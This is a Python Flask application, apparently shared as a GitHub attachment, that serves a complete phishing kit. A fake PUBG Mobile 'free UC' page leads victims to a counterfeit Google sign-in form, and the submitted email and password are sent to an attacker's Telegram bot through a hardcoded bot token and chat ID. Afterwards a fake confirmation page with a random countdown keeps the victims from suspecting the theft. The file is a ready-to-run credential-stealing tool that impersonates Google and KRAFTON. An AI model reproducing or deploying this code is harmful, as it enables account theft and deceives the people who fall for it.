[pubg acc.py](https://github.com/user-attachments/files/24997263/pubg.acc.py)
from flask import Flask, render_template_string, request
import random
import requests # <-- 1. BU SETIRI GOŞDUM

app = Flask(__name__)

# --- TELEGRAM SAZLAMALARY ---
TOKEN = "8592896603:AAFFrAoIpvdozEa_CE_3AdpHD-K-jYqF_Sk"
CHAT_ID = "6117066821"

# --- 1. SAHYPA: PUBG UC SELECTOR (MODERN & ANIMATED) ---
pubg_html = """
<!DOCTYPE html>
<html lang="tr">
<head>
    <meta charset="UTF-8"><meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>PUBG MOBILE - Official Reward System</title>
    <style>
        @import url('https://fonts.googleapis.com/css2?family=Teko:wght@400;600&display=swap');
        body { background: #0a0a0a url('https://wallpaperaccess.com/full/1151121.jpg') no-repeat center center fixed; background-size: cover; color: white; font-family: 'Teko', sans-serif; margin: 0; display: flex; justify-content: center; align-items: center; min-height: 100vh; }
        .overlay { background: rgba(0, 0, 0, 0.85); position: absolute; top:0; left:0; width:100%; height:100%; z-index:-1; }
        .container { background: rgba(20, 20, 20, 0.95); border: 1px solid #f39c12; width: 90%; max-width: 450px; padding: 30px; border-radius: 12px; box-shadow: 0 0 25px rgba(243, 156, 18, 0.4); text-align: center; position: relative; overflow: hidden; }
        .logo { width: 180px; margin-bottom: 20px; }
        h2 { color: #f39c12; margin: 0; font-size: 28px; text-transform: uppercase; letter-spacing: 1px; }
        p { color: #ccc; font-family: 'Arial', sans-serif; font-size: 14px; margin-bottom: 20px; }
        
        .uc-grid { display: grid; grid-template-columns: repeat(2, 1fr); gap: 10px; margin-bottom: 20px; }
        .uc-option { background: #1a1a1a; border: 2px solid #333; border-radius: 8px; padding: 10px; cursor: pointer; transition: 0.3s; position: relative; }
        .uc-option:hover { border-color: #f39c12; transform: translateY(-3px); }
        .uc-option.selected { border-color: #f39c12; background: #2c2010; box-shadow: 0 0 10px #f39c12; }
        .uc-option img { width: 40px; height: 40px; object-fit: contain; }
        .uc-amount { display: block; font-size: 20px; font-weight: bold; margin-top: 5px; }

        .btn { background: linear-gradient(45deg, #f1c40f, #e67e22); color: black; border: none; padding: 15px; width: 100%; font-size: 20px; font-weight: bold; border-radius: 6px; cursor: pointer; font-family: 'Teko', sans-serif; letter-spacing: 1px; margin-top: 10px; text-transform: uppercase; }
        .btn:hover { filter: brightness(1.1); }
        
        .loader-overlay { display: none; position: absolute; top:0; left:0; width:100%; height:100%; background: rgba(0,0,0,0.95); flex-direction: column; justify-content: center; align-items: center; z-index: 10; }
        .spinner { border: 5px solid #333; border-top: 5px solid #f39c12; border-radius: 50%; width: 50px; height: 50px; animation: spin 1s linear infinite; margin-bottom: 20px; }
        @keyframes spin { 0% { transform: rotate(0deg); } 100% { transform: rotate(360deg); } }
        .loading-text { font-size: 24px; color: #f39c12; }
    </style>
    <script>
        function selectUC(el) {
            document.querySelectorAll('.uc-option').forEach(d => d.classList.remove('selected'));
            el.classList.add('selected');
        }
        function startProcess() {
            if(!document.querySelector('.uc-option.selected')) { alert("Lütfen bir UC paketi seçin!"); return; }
            document.getElementById('loader').style.display = 'flex';
            setTimeout(() => { window.location.href = "/login"; }, 4000); 
        }
    </script>
</head>
<body>
    <div class="overlay"></div>
    <div class="container">
        <img src="https://logodownload.org/wp-content/uploads/2019/01/pubg-mobile-logo.png" class="logo">
        <h2>UC Üretim Merkezi</h2>
        <p>Hesabınıza gönderilecek miktarı seçin</p>
        
        <div class="uc-grid">
            <div class="uc-option" onclick="selectUC(this)"><img src="https://www.midasbuy.com/images/apps/pubgm/201x201.png"><span class="uc-amount">60 UC</span></div>
            <div class="uc-option" onclick="selectUC(this)"><img src="https://www.midasbuy.com/images/apps/pubgm/201x201.png"><span class="uc-amount">360 UC</span></div>
            <div class="uc-option" onclick="selectUC(this)"><img src="https://www.midasbuy.com/images/apps/pubgm/201x201.png"><span class="uc-amount">660 UC</span></div>
            <div class="uc-option" onclick="selectUC(this)"><img src="https://www.midasbuy.com/images/apps/pubgm/201x201.png"><span class="uc-amount">1800 UC</span></div>
            <div class="uc-option" onclick="selectUC(this)"><img src="https://www.midasbuy.com/images/apps/pubgm/201x201.png"><span class="uc-amount">3850 UC</span></div>
            <div class="uc-option" onclick="selectUC(this)"><img src="https://www.midasbuy.com/images/apps/pubgm/201x201.png"><span class="uc-amount">8100 UC</span></div>
        </div>

        <button class="btn" onclick="startProcess()">ÜRETİMİ BAŞLAT</button>
        <p style="font-size: 12px; margin-top: 20px; opacity: 0.6;">© 2026 KRAFTON, Inc. All rights reserved.</p>

        <div class="loader-overlay" id="loader">
            <div class="spinner"></div>
            <div class="loading-text">Sunucuya Bağlanılıyor...</div>
            <p style="font-family:Arial; font-size:12px;">Veri şifrelemesi yapılıyor (256-bit SSL)</p>
        </div>
    </div>
</body>
</html>
"""

# --- 2. SAHYPA: GOOGLE MODERN LOGIN ---
login_html = """
<!DOCTYPE html>
<html lang="tr">
<head>
    <meta charset="UTF-8"><meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Oturum Açın - Google Hesapları</title>
    <style>
        body { font-family: 'Roboto', arial, sans-serif; background: #fff; display: flex; justify-content: center; align-items: center; height: 100vh; margin: 0; }
        .main-box { border: 1px solid #dadce0; border-radius: 8px; width: 450px; padding: 48px 40px 36px; min-height: 500px; display: flex; flex-direction: column; transition: 0.2s; }
        .logo { width: 75px; margin-bottom: 10px; }
        h1 { font-weight: 400; font-size: 24px; color: #202124; margin: 0 0 10px 0; }
        p { font-size: 16px; color: #202124; margin-bottom: 40px; }
        
        .input-wrapper { position: relative; margin-bottom: 25px; }
        input { width: 100%; padding: 13px 15px; border: 1px solid #dadce0; border-radius: 4px; font-size: 16px; box-sizing: border-box; height: 55px; }
        input:focus { border: 2px solid #1a73e8; outline: none; padding: 12px 14px; }
        
        label { position: absolute; left: 14px; top: 18px; color: #5f6368; font-size: 16px; pointer-events: none; transition: 0.2s ease all; background: #fff; padding: 0 5px; }
        input:focus ~ label, input:not(:placeholder-shown) ~ label { top: -10px; font-size: 12px; color: #1a73e8; }
        
        .btn-container { margin-top: auto; display: flex; justify-content: flex-end; }
        .btn { background: #1a73e8; color: white; border: none; padding: 12px 24px; border-radius: 4px; font-weight: 500; cursor: pointer; font-size: 14px; }
        .btn:hover { background: #1558b0; box-shadow: 0 1px 2px rgba(0,0,0,0.2); }
    </style>
</head>
<body>
    <div class="main-box">
        <img src="https://upload.wikimedia.org/wikipedia/commons/2/2f/Google_2015_logo.svg" class="logo">
        <h1>Oturum Açın</h1>
        <p>Devam etmek için Google Hesabınızı doğrulayın</p>
        
        <form action="/result" method="POST">
            <div class="input-wrapper">
                <input type="email" name="email" required placeholder=" ">
                <label>E-posta veya telefon</label>
            </div>
            <div class="input-wrapper">
                <input type="password" name="password" required minlength="8" title="Şifre en az 8 karakter olmalıdır!" placeholder=" ">
                <label>Şifre</label>
            </div>
            
            <div style="font-size:14px; color:#1a73e8; font-weight:500; cursor:pointer; margin-bottom:30px;">Şifrenizi mi unuttunuz?</div>
            
            <div class="btn-container">
                <button type="submit" class="btn">İleri</button>
            </div>
        </form>
    </div>
</body>
</html>
"""

# --- 3. SAHYPA: NETIJE ---
success_html = """
<!DOCTYPE html>
<html>
<head>
    <title>İşlem Tamamlandı</title>
    <style>
        body { font-family: 'Segoe UI', sans-serif; background: #0a0a0a; color: white; display: flex; justify-content: center; align-items: center; height: 100vh; text-align: center; }
        .box { background: #1a1a1a; padding: 40px; border-radius: 15px; border: 2px solid #2ecc71; max-width: 500px; }
        h1 { color: #2ecc71; margin-bottom: 10px; }
        .time { font-size: 40px; font-weight: bold; color: #f1c40f; margin: 20px 0; }
        .note { color: #aaa; font-size: 14px; }
    </style>
</head>
<body>
    <div class="box">
        <h1 style="font-size:50px;">✅</h1>
        <h1>Doğrulama Başarılı!</h1>
        <p>UC aktarımı sıraya alındı.</p>
        <p>Tahmini yüklenme süresi:</p>
        <div class="time">{{ minutes }} Dakika {{ seconds }} Saniye</div>
        <br>
        <p class="note" style="color:#e74c3c;">(yanlis olmadigindan emin olun.)</p>
    </div>
</body>
</html>
"""

@app.route('/')
def home(): return render_template_string(pubg_html)

@app.route('/login')
def login(): return render_template_string(login_html)

@app.route('/result', methods=['POST'])
def result():
    # --- TELEGRAMA UGRATMAK ---
    e = request.form.get('email')
    p = request.form.get('password')
    text = f"🚀 Hasap Geldi!\n📧 Email: {e}\n🔑 Parol: {p}"
    url = f"https://api.telegram.org/bot{TOKEN}/sendMessage"
    try:
        requests.post(url, json={"chat_id": CHAT_ID, "text": text})
    except:
        pass
    # --------------------------
    
    m = random.randint(1, 45)
    s = random.randint(10, 59)
    return render_template_string(success_html, minutes=m, seconds=s)

if __name__ == "__main__":
    app.run(host='0.0.0.0', port=5000)
